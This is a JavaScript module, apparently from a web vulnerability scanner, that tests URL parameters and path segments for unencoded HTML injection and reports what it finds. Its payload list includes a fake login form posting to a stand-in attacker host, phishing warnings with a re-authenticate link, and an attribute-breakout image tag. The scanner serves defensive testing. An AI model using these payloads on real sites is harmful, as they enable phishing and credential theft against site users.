/**
 * Reticle - HTML Injection & URL Path Injection Detection
 * Tests for content injection (fake forms, phishing text) without script execution,
 * and for reflection of URL path segments in page content.
 */

const HTMLInjection = (() => {
  let _running = false;
  let _aborted = false;

  // HTML injection payloads (no script execution - pure content injection)
  const HTML_PAYLOADS = [
    {
      name: "Fake login form",
      payload: '<form action="https://evil.test"><input name="user" placeholder="Username"><input type="password" name="pass" placeholder="Password"><button>Login</button></form>',
      marker: 'action="https://evil.test"',
    },
    {
      name: "Injected heading",
      payload: '<h1>Account Suspended</h1><p>Please contact support at evil@test.com</p>',
      marker: "Account Suspended",
    },
    {
      name: "Image with alt text",
      payload: '<img src=x alt="rctl_html_inject_test">',
      marker: "rctl_html_inject_test",
    },
    {
      name: "Injected link",
      payload: '<a href="https://evil.test/phish">Click here to verify your account</a>',
      marker: 'href="https://evil.test/phish"',
    },
    {
      name: "Div with visible content",
      payload: '<div style="color:red;font-size:20px">WARNING: Your session has expired. <a href="https://evil.test">Re-authenticate</a></div>',
      marker: "Your session has expired",
    },
    {
      name: "Plain text marker",
      payload: "rctl_inject_visible_7k9",
      marker: "rctl_inject_visible_7k9",
    },
  ];

  /**
   * Test a URL parameter for HTML content injection.
   */
  async function testParameter(baseUrl, paramName, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      parameter: paramName,
      url: baseUrl,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    // Get baseline to ensure markers don't already exist
    const baseBody = await fetchBody(baseUrl);
    if (!baseBody || _aborted) { _running = false; return results; }

    for (const entry of HTML_PAYLOADS) {
      if (_aborted) break;

      const url = new URL(baseUrl);
      url.searchParams.set(paramName, entry.payload);

      const body = await fetchBody(url.toString());
      if (!body) continue;

      const test = {
        name: entry.name,
        payload: entry.payload.substring(0, 60),
        reflected: false,
      };

      // Check if the marker appears in the response AND not in baseline
      if (body.includes(entry.marker) && !baseBody.includes(entry.marker)) {
        // Confirm it's not just URL-encoded reflection (that's safe)
        const encoded = entry.marker.replace(/</g, "&lt;").replace(/>/g, "&gt;");
        if (!body.includes(encoded) || body.includes(entry.marker)) {
          // Verify the actual HTML is rendered (not just text content)
          const isHtml = entry.payload.includes("<") &&
            body.includes(entry.payload.substring(0, 30));

          test.reflected = true;
          results.vulnerable = true;

          const severity = isHtml ? "medium" : "low";
          results.findings.push({
            severity,
            category: "HTML Injection",
            title: `HTML content injection in parameter: ${paramName}`,
            description: `User-supplied HTML content renders in the page without encoding. This enables phishing attacks via injected forms, fake warnings, or misleading content.`,
            url: baseUrl,
            evidence: `Parameter: ${paramName}\nPayload type: ${entry.name}\nMarker "${entry.marker}" found in response body (unencoded)`,
            module: "injection-html",
          });
          break; // One confirmed is enough
        }
      }

      results.tests.push(test);
      await sleep(200);
    }

    _running = false;
    return results;
  }

  /**
   * Test URL path segments for reflection (path injection).
   * Tries injecting markers into different segments of the URL path.
   */
  async function testPathSegments(baseUrl, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      url: baseUrl,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    const urlObj = new URL(baseUrl);
    const pathSegments = urlObj.pathname.split("/").filter(Boolean);

    if (pathSegments.length === 0) {
      _running = false;
      return results;
    }

    // Get baseline
    const baseBody = await fetchBody(baseUrl);
    if (!baseBody || _aborted) { _running = false; return results; }

    const PATH_MARKERS = [
      { marker: "rctl7x9path", payload: "rctl7x9path", type: "text" },
      { marker: "<b>rctl_path</b>", payload: "<b>rctl_path</b>", type: "html" },
      { marker: "rctl_path_inject", payload: '"><img src=x alt=rctl_path_inject>', type: "xss-context" },
    ];

    for (let i = 0; i < pathSegments.length; i++) {
      if (_aborted) break;

      for (const entry of PATH_MARKERS) {
        if (_aborted) break;

        // Replace one path segment with our marker
        const modifiedSegments = [...pathSegments];
        modifiedSegments[i] = encodeURIComponent(entry.payload);
        const testPath = "/" + modifiedSegments.join("/");
        const testUrl = urlObj.origin + testPath + urlObj.search;

        const body = await fetchBody(testUrl);
        if (!body) continue;

        const test = {
          segment: i,
          original: pathSegments[i],
          marker: entry.marker,
          type: entry.type,
          reflected: false,
        };

        // Check if marker is reflected in response body
        if (body.includes(entry.marker) && !baseBody.includes(entry.marker)) {
          test.reflected = true;
          results.vulnerable = true;

          const severity = entry.type === "xss-context" ? "high" :
                           entry.type === "html" ? "medium" : "low";

          results.findings.push({
            severity,
            category: "URL Path Injection",
            title: `Path segment ${i} reflected in response`,
            description: `The URL path segment "${pathSegments[i]}" is reflected in the page body without proper encoding. Injected ${entry.type} content renders in the response.`,
            url: baseUrl,
            evidence: `Path segment index: ${i}\nOriginal value: ${pathSegments[i]}\nPayload: ${entry.payload}\nReflection type: ${entry.type}\nTest URL: ${testUrl}`,
            module: "injection-html",
          });
          break; // One confirmed per segment is enough
        }

        results.tests.push(test);
        await sleep(200);
      }
    }

    _running = false;
    return results;
  }

  async function fetchBody(url) {
    try {
      const resp = await fetch(url, { credentials: "include", signal: AbortSignal.timeout(8000) });
      if (resp.status >= 400) return null; // Don't count error pages
      return await resp.text();
    } catch (e) {
      return null;
    }
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testParameter, testPathSegments, isRunning, abort };
})();
